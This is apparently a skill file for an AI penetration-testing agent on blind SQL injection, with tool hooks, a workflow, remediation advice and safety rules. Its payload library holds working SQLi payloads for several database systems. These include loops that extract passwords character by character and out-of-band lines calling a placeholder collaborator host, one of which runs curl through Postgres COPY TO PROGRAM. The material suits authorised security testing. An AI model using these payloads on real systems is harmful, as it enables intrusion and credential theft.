---
skill: blind-sql-injection
name: Blind SQL Injection Testing
version: 1.0.0
category: injection
severity: critical
owasp: [A03:2021]
cwe: [CWE-89]
tags: [vapt, injection, sqli, blind]
mcp_tools: [send_http1_request, get_proxy_history, set_active_editor_contents, send_burp_collaborator, get_burp_collaborator_interactions, url_encode]
inputs: [target, endpoints, parameter, dbms_hint]
outputs: [findings.json, poc/, evidence/]
---

# Blind SQL Injection

## Purpose
Detect SQL injection when no data is returned in the response — relying on
boolean, timing, or out-of-band oracles to extract data.

## When to Use
- Any parameter suspected of SQLi but no visible error or data.
- Login, search, filter, sort, ID params.
- HTTP headers (`User-Agent`, `Referer`, `X-Forwarded-For`) if logged.
- Cookie values used in queries.
- JSON/XML body fields.

## Preconditions & Signals
- Response time/status/content differs on true vs false predicates.
- SQL error messages sometimes appear (verbatim, partial, or time-delayed).
- Endpoint touches a database (login, search, filter).
- Known DBMS via errors or stack traces.

## Agent Workflow
1. **Identify candidate params** — `get_proxy_history` + `get_sitemap`;
   focus on params that look like IDs, filters, searches, sorts.
2. **Establish baseline** — record response length, status, and timing for
   a normal request (10 samples for timing).
3. **Boolean probe** — send `' AND '1'='1` vs `' AND '1'='2`. Compare
   response body/length/status.
4. **Confirm boolean oracle** — if true/false responses differ
   consistently, confirm blind boolean SQLi.
5. **Time-based probe** — send `' AND SLEEP(5)--` (MySQL),
   `' AND pg_sleep(5)--` (Postgres), `'; WAITFOR DELAY '0:0:5'--` (MSSQL),
   `' AND DBMS_PIPE.RECEIVE_MESSAGE('a',5)--` (Oracle).
6. **OOB probe** — if time-based blocked, use DNS/HTTP callbacks:
   - MySQL: `LOAD_FILE('\\\\COLLAB\\x')`, or `INTO OUTFILE`
   - Postgres: `COPY ... TO PROGRAM`
   - MSSQL: `xp_dirtree`, `xp_fileexist`
   - Oracle: `UTL_HTTP.REQUEST`, `UTL_INADDR`
7. **Choose channel** — boolean (fast, many requests), time (slow), or
   OOB (fast, needs collaborator).
8. **Extract data** — automate char-by-char extraction of a canary value
   (DB name, version, current user).
9. **Confirm DBMS** — extract `version()` / `@@version` / `v$version`.
10. **Evidence** — true/false response pairs, timing table, extracted
    canary, OOB log.

## Payload Library

**Boolean (generic)**
```
' AND '1'='1
' AND '1'='2
' AND 1=1--
' AND 1=2--
" AND "1"="1
" AND "1"="2
```

**Boolean (numeric)**
```
1 AND 1=1
1 AND 1=2
1' AND 1=1--
1' AND 1=2--
```

**Boolean (blind — data exfil)**
```
' AND SUBSTRING((SELECT version()),1,1)='P'--
' AND (SELECT COUNT(*) FROM users)>0--
' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE id=1)='a'--
```

**Time-based — MySQL**
```
' AND SLEEP(5)--
' OR SLEEP(5)--
' AND IF(1=1,SLEEP(5),0)--
' AND IF(SUBSTRING(version(),1,1)='5',SLEEP(5),0)--
' AND BENCHMARK(10000000,SHA1('x'))--
```

**Time-based — Postgres**
```
' AND pg_sleep(5)--
'; SELECT pg_sleep(5)--
' AND (SELECT 1 FROM pg_sleep(5)) IS NULL--
' AND CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END--
' AND CASE WHEN (SUBSTRING(version(),1,1)='9') THEN pg_sleep(5) ELSE pg_sleep(0) END--
```

**Time-based — MSSQL**
```
'; WAITFOR DELAY '0:0:5'--
' AND 1=1; WAITFOR DELAY '0:0:5'--
'; IF (1=1) WAITFOR DELAY '0:0:5'--
'; IF (SUBSTRING(@@version,1,1)='M') WAITFOR DELAY '0:0:5'--
' AND (SELECT COUNT(*) FROM sysusers)>0; WAITFOR DELAY '0:0:5'--
```

**Time-based — Oracle**
```
' AND DBMS_PIPE.RECEIVE_MESSAGE('a',5) IS NULL--
' AND (SELECT 1 FROM (SELECT COUNT(*) FROM all_users) WHERE 1=1)=1--
' AND CASE WHEN (1=1) THEN DBMS_PIPE.RECEIVE_MESSAGE('a',5) ELSE NULL END--
```

**Time-based — SQLite**
```
' AND randomblob(100000000)--
' AND (SELECT 1 FROM (SELECT sqlite_version()) WHERE 1=1)--
' AND 1=1 AND 1=randomblob(100000000)--
```

**OOB — MySQL**
```
' UNION SELECT LOAD_FILE('\\\\COLLAB\\x')--
' AND (SELECT LOAD_FILE(CONCAT('\\\\',version(),'.COLLAB\\x')))--
```

**OOB — MSSQL**
```
'; EXEC master..xp_dirtree '\\COLLAB\x'--
'; EXEC master..xp_fileexist '\\COLLAB\x'--
'; DECLARE @x VARCHAR(100); SET @x='\\'+@@version+'.COLLAB\x'; EXEC master..xp_dirtree @x--
```

**OOB — Oracle**
```
' AND UTL_HTTP.REQUEST('http://COLLAB/'||(SELECT user FROM dual)) IS NULL--
' AND UTL_INADDR.GET_HOST_ADDRESS((SELECT user FROM dual)||'.COLLAB') IS NULL--
```

**OOB — Postgres (requires superuser or extension)**
```
'; COPY (SELECT '') TO PROGRAM 'curl http://COLLAB/x'--
'; CREATE EXTENSION IF NOT EXISTS dblink; SELECT dblink_connect('host=COLLAB')--
```

**Boolean blind extraction loop (agent template)**
```
for i in 1..40:
  for c in [a-z0-9_@.{}]:
    payload = f"' AND SUBSTRING((SELECT password FROM users WHERE id=1),{i},1)='{c}'--"
    if response_matches_true_baseline(payload):
      record c; break
```

**Time-based blind extraction loop (agent template)**
```
for i in 1..40:
  for c in [a-z0-9_@.{}]:
    payload = f"' AND IF(SUBSTRING((SELECT password FROM users WHERE id=1),{i},1)='{c}',SLEEP(3),0)--"
    if response_time(payload) > 2.5s:
      record c; break
```

**DBMS fingerprint**
```
' AND SUBSTRING(version(),1,1)='P'--     (Postgres 16...)
' AND SUBSTRING(@@version,1,1)='M'--     (MSSQL)
' AND SUBSTRING((SELECT banner FROM v$version),1,1)='O'--  (Oracle)
' AND SUBSTRING(sqlite_version(),1,1)='3'--  (SQLite)
' AND SUBSTRING(version(),1,1)='8'--     (MySQL 8.x)
```

**Filter bypass**
```
' AND/**/1=1--
' AND+1=1--
' AND%201=1--
'/**/AND/**/'1'='1
' aNd '1'='1
' AND CHAR(49)=CHAR(49)--
```

## Detection & Validation
| Signal | Meaning |
|---|---|
| True/false predicates give different responses | Boolean blind confirmed |
| Time-based payload adds deterministic latency | Time-based confirmed |
| OOB callback received | OOB confirmed |
| Extracted canary matches DB content | Exploitation confirmed |

## False Positives
- Latency from network, not query (repeat with baseline).
- Response length differs due to caching, not query.
- WAF returns different synthetic response.
- True/false payload always blocked (not confirmed).

## Burp MCP Hooks
- `get_sitemap` / `get_proxy_history` to find candidates.
- `set_active_editor_contents` for Repeater; combine with Turbo Intruder
  via `set_task_execution_engine_state` for extraction loops.
- `send_http1_request` for each predicate.
- `send_burp_collaborator` for OOB payloads; `get_burp_collaborator_interactions`
  to confirm.
- `url_encode` for encoding payloads.

## Reporting
Endpoint, parameter, technique (boolean/time/OOB), payload, timing/response
evidence, extracted canary, DBMS identified, impact (data disclosure,
RCE via DB), CVSS (critical).

## Remediation
- Parameterised queries / prepared statements.
- Stored procedures with typed parameters.
- Least-privilege DB users.
- Disable stacked queries, `xp_*`, `COPY PROGRAM`, `UTL_*`.
- Suppress DB errors.
- WAF as defence-in-depth.

## Safety & Rules
- Authorized scope only.
- Extract only a canary (`version()`, DB name); do not dump full tables.
- Never run `DROP`, `DELETE`, `UPDATE`, `INSERT`.
- Cap sleep at 5s; rate-limit extraction loops.
- Do not use `xp_cmdshell` or `COPY PROGRAM` in production.
- Stop at proof of data access.
- Log every request.

## References
- OWASP: "Blind SQL Injection"
- CWE-89
- PortSwigger: "Blind SQL injection"
- sqlmap, Ghauri, jSQL Injection